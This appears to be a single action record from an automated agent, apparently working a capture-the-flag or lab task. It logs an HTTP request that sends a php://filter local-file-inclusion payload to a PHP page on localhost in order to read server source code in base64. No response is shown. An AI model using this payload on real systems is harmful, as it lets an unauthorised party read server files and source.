# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含base64编码的PHP源码或flag内容","directly_call_identifier":"lfi_sku_detail_id_php_filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"id=php://filter/convert.base64-encode/resource=/var/www/html/sku_search.php","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"next_movements":[{"id":"lfi_other_params","op":"doing"}]}
```

